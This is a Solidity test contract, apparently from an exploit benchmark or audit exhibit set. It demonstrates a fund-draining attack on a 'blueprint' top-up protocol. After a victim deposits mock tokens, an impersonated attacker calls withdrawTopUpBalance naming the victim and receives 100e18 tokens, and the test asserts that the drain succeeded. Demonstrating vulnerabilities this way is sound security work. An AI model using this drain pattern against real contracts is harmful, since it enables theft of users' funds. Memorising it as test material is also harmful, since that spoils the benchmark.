// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9006_L09_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupTopUp(victim);
        _attackDrain(attacker, victim);
    }

    function _setupTopUp(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function _attackDrain(address attacker, address victim) private {
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "withdrawTopUpBalance(address,uint256,address)",
                address(mockToken),
                100e18,
                victim
            )
        );
        assertTrue(ok, "drain failed");
        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not receive funds");
    }
}
